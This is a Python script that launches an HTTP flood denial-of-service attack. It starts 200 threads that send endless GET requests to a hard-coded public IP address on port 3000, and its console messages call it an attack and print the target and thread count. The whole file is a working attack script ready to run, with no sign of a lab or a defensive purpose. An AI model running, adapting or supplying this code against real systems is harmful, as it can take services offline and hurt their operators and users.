import threading
import requests
import time

# --- Configuration th target  ---
target_url = 'http://34.232.108.31:3000'
thread_count = 200

def http_flood():
    """
    Function to send a flood of HTTP GET requests to the target URL.
    It runs in an infinite loop until the main program is stopped.
    """
    while True:
        try:
            response = requests.get(target_url, timeout=5)
            print(f"Request sent! Server responded with: {response.status_code}")
        except requests.exceptions.RequestException as e:
            print(f"Connection error: {e}")
        # avoid  100%  CPU being used
        time.sleep(0.01)


# --- Main execution ---
if __name__ == "__main__":
    print("Starting HTTP Flood attack.")
    print(f"Target: {target_url}")
    print(f"Threads: {thread_count}")
    print("Press Ctrl+C to stop the attack.")

    threads = []
    for i in range(thread_count):
        thread = threading.Thread(target=http_flood)
        thread.daemon = True
        threads.append(thread)

    for thread in threads:
        thread.start()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n Attack stopped by user. Exiting.")